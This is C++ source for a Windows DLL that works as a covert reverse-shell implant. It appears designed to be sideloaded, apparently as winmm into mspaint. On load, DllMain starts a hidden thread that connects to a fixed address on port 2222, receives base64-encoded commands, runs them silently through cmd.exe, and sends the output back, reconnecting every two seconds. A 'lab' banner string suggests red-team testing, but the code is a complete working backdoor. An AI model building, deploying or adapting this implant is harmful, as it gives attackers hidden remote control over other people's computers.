#include <winsock2.h>
#include <ws2tcpip.h>
#include <cassert>
#include <cstddef>
#include <windows.h>
#include <processthreadsapi.h>
#include <stdio.h>
#include <string.h>
#include <stringapiset.h>
#include <winnls.h>

const size_t MAXIMUM_BUFFER_SIZE = 1000000;
static const char BASE64_ALPHABET[] =
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static char output_buffer[MAXIMUM_BUFFER_SIZE];
static char command_buffer[MAXIMUM_BUFFER_SIZE];
static const char IP_BUFFER[45] = "192.168.168.50";
static const char *MARK = "CAND:mspaint_winmm:";

static int base64_value(char character) {
  if (character >= 'A' && character <= 'Z')
    return character - 'A';
  if (character >= 'a' && character <= 'z')
    return character - 'a' + 26;
  if (character >= '0' && character <= '9')
    return character - '0' + 52;
  if (character == '+')
    return 62;
  if (character == '/')
    return 63;
  return -1;
}
static int base64_decode(const char *input, char *output,
                         int maximum_output_length) {
  int accumulator = 0, bits = 0, output_length = 0;
  for (const char *pointer = input;
       *pointer && output_length < maximum_output_length; ++pointer) {
    if (*pointer == '=')
      break;
    int value = base64_value(*pointer);
    if (value < 0)
      continue;
    accumulator = (accumulator << 6) | value;
    bits += 6;
    if (bits >= 8) {
      bits -= 8;
      output[output_length++] = (char)((accumulator >> bits) & 255);
    }
  }
  output[output_length] = 0;
  return output_length;
}
static int base64_encode(const char *input, int input_length, char *output) {
  int accumulator = 0, bits = 0, output_length = 0;
  for (int i = 0; i < input_length; ++i) {
    accumulator = (accumulator << 8) | (unsigned char)input[i];
    bits += 8;
    while (bits >= 6) {
      bits -= 6;
      output[output_length++] = BASE64_ALPHABET[(accumulator >> bits) & 63];
    }
  }
  if (bits)
    output[output_length++] = BASE64_ALPHABET[(accumulator << (6 - bits)) & 63];
  while (output_length % 4)
    output[output_length++] = '=';
  output[output_length] = 0;
  return output_length;
}
static int send_all(SOCKET socket_handle, const char *data, int data_length) {
  int bytes_sent = 0;
  while (bytes_sent < data_length) {
    int result =
        send(socket_handle, data + bytes_sent, data_length - bytes_sent, 0);
    if (result <= 0)
      return 0;
    bytes_sent += result;
  }
  return 1;
}

// Creates a temporary file that is deleted automatically when its last handle
// closes. Returns the handle, or INVALID_HANDLE_VALUE on failure.
static HANDLE create_temp_file(char *path, size_t path_size) {
  char temporary_directory[MAX_PATH];
  GetTempPathA(MAX_PATH, temporary_directory);
  GetTempFileNameA(temporary_directory, "tmp", 0, path);
  SECURITY_ATTRIBUTES security_attributes{
      .nLength = sizeof(security_attributes), .bInheritHandle = TRUE};
  return CreateFileA(
      path, GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
      &security_attributes, CREATE_ALWAYS,
      FILE_ATTRIBUTE_TEMPORARY | FILE_FLAG_DELETE_ON_CLOSE, NULL);
}

// Launches cmd.exe with the given stdio handles. Returns true on success.
static bool launch_process(const wchar_t *command_line,
                           HANDLE standard_input_handle,
                           HANDLE standard_output_handle,
                           HANDLE standard_error_handle,
                           PROCESS_INFORMATION *process_information) {
  STARTUPINFOW startup_information{.cb = sizeof(startup_information),
                                   .dwFlags = STARTF_USESTDHANDLES,
                                   .hStdInput = standard_input_handle,
                                   .hStdOutput = standard_output_handle,
                                   .hStdError = standard_error_handle};
  return CreateProcessW(NULL, const_cast<LPWSTR>(command_line), NULL, NULL,
                        TRUE, CREATE_NO_WINDOW, NULL, NULL,
                        &startup_information, process_information) != 0;
}

// Reads a file into output starting at offset. Returns the new write position.
static int read_file_into(const char *file_path, char *output, int offset,
                          int maximum_output_length) {
  HANDLE file_handle =
      CreateFileA(file_path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING,
                  FILE_ATTRIBUTE_NORMAL, NULL);
  if (file_handle == INVALID_HANDLE_VALUE)
    return offset;
  int write_position = offset;
  for (;;) {
    DWORD bytes_read = 0;
    if (!ReadFile(file_handle, output + write_position,
                  (DWORD)(maximum_output_length - write_position - 1),
                  &bytes_read, NULL) ||
        bytes_read == 0)
      break;
    write_position += (int)bytes_read;
  }
  output[write_position] = 0;
  CloseHandle(file_handle);
  return write_position;
}

static void run_command_and_capture_output(const char *command,
                                           int command_length,
                                           char output[MAXIMUM_BUFFER_SIZE]) {
  assert(command_length < MAXIMUM_BUFFER_SIZE);

  // Temp files instead of pipes: no pipe buffer, no deadlock, no reader
  // threads.
  char standard_output_path[MAX_PATH], standard_error_path[MAX_PATH];
  SECURITY_ATTRIBUTES pipe_attributes{.nLength = sizeof(pipe_attributes),
                                      .bInheritHandle = TRUE};

  HANDLE standard_input_handle =
      CreateFileA("NUL", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                  &pipe_attributes, OPEN_EXISTING, 0, NULL);
  HANDLE standard_output_handle =
      create_temp_file(standard_output_path, MAX_PATH);
  HANDLE standard_error_handle =
      create_temp_file(standard_error_path, MAX_PATH);

  if (standard_input_handle == INVALID_HANDLE_VALUE ||
      standard_output_handle == INVALID_HANDLE_VALUE ||
      standard_error_handle == INVALID_HANDLE_VALUE) {
    snprintf(output, MAXIMUM_BUFFER_SIZE, "ERROR: tempfile %lu",
             (unsigned long)GetLastError());
    if (standard_input_handle != INVALID_HANDLE_VALUE)
      CloseHandle(standard_input_handle);
    if (standard_output_handle != INVALID_HANDLE_VALUE)
      CloseHandle(standard_output_handle);
    if (standard_error_handle != INVALID_HANDLE_VALUE)
      CloseHandle(standard_error_handle);
    return;
  }

  static char full_command_utf8[MAXIMUM_BUFFER_SIZE];
  snprintf(full_command_utf8, sizeof(full_command_utf8) - 1, "cmd.exe /c %s",
           command);

  static wchar_t full_command_wide[MAXIMUM_BUFFER_SIZE];
  MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, full_command_utf8, -1,
                      full_command_wide, MAXIMUM_BUFFER_SIZE);

  PROCESS_INFORMATION process_information{};
  if (!launch_process(full_command_wide, standard_input_handle,
                      standard_output_handle, standard_error_handle,
                      &process_information)) {
    snprintf(output, MAXIMUM_BUFFER_SIZE, "ERROR: createproc %lu",
             (unsigned long)GetLastError());
    CloseHandle(standard_input_handle);
    CloseHandle(standard_output_handle);
    CloseHandle(standard_error_handle);
    return;
  }

  // No pipe buffer to drain, so this returns as soon as the process exits.
  DWORD wait_result = WaitForSingleObject(process_information.hProcess, 12000);
  int output_length = snprintf(output, MAXIMUM_BUFFER_SIZE, "%s", MARK);
  if (wait_result == WAIT_TIMEOUT) {
    TerminateProcess(process_information.hProcess, 1);
    WaitForSingleObject(process_information.hProcess, 2000);
    output_length +=
        snprintf(output + output_length,
                 MAXIMUM_BUFFER_SIZE - output_length - 1, "TIMEOUT\n");
  }

  // Close the write handles so the temp files are fully flushed and readable.
  CloseHandle(standard_input_handle);
  CloseHandle(standard_output_handle);
  CloseHandle(standard_error_handle);
  CloseHandle(process_information.hProcess);
  CloseHandle(process_information.hThread);

  // Read the stdout temp file.
  output_length = read_file_into(standard_output_path, output, output_length,
                                 MAXIMUM_BUFFER_SIZE);
  output_length +=
      snprintf(output + output_length, MAXIMUM_BUFFER_SIZE - output_length - 1,
               "\n--stderr--\n");

  // Read the stderr temp file.
  output_length = read_file_into(standard_error_path, output, output_length,
                                 MAXIMUM_BUFFER_SIZE);
}

static void bridge_session_loop(void) {
  SOCKET socket_handle = socket(AF_INET, SOCK_STREAM, 0);
  struct sockaddr_in server_address;
  memset(&server_address, 0, sizeof(server_address));
  server_address.sin_family = AF_INET;
  server_address.sin_port = htons(2222);
  InetPtonA(AF_INET, IP_BUFFER, &server_address.sin_addr);
  if (connect(socket_handle, (struct sockaddr *)&server_address,
              sizeof(server_address)) < 0) {
    closesocket(socket_handle);
    return;
  }
  send_all(socket_handle, "ocbridge-lab-2026\n", 18);
  static char command_line_buffer[140000];
  for (;;) {
    int line_length = 0;
    char received_char;
    int recv_result;
    while (line_length < (int)sizeof(command_line_buffer) - 1) {
      recv_result = recv(socket_handle, &received_char, 1, 0);
      if (recv_result <= 0) {
        closesocket(socket_handle);
        return;
      }
      if (received_char == '\n')
        break;
      if (received_char != '\r')
        command_line_buffer[line_length++] = received_char;
    }
    command_line_buffer[line_length] = 0;
    if (!line_length)
      continue;
    int command_length = base64_decode(command_line_buffer, command_buffer,
                                       sizeof(command_buffer) - 1);
    if (!command_length)
      continue;
    command_buffer[command_length] = 0;
    run_command_and_capture_output(command_buffer, command_length,
                                   output_buffer);
    int output_length = (int)strlen(output_buffer);
    static char encoded_output[1200000];
    int encoded_length =
        base64_encode(output_buffer, output_length, encoded_output);
    encoded_output[encoded_length++] = '\n';
    if (!send_all(socket_handle, encoded_output, encoded_length)) {
      closesocket(socket_handle);
      return;
    }
  }
}
static DWORD WINAPI worker_thread_entry(LPVOID) {
  WSADATA wsa_data;
  WSAStartup(MAKEWORD(2, 2), &wsa_data);
  for (;;) {
    bridge_session_loop();
    Sleep(2000);
  }
  return 0;
}

extern "C" __declspec(dllexport) void stub(void) {}

static HANDLE worker_handle = NULL;

BOOL APIENTRY DllMain(HMODULE module_handle, DWORD reason, LPVOID) {
  if (reason == DLL_PROCESS_ATTACH) {
    DisableThreadLibraryCalls(module_handle);
    worker_handle = CreateThread(0, 0, worker_thread_entry, 0, 0, 0);
  }
  return TRUE;
}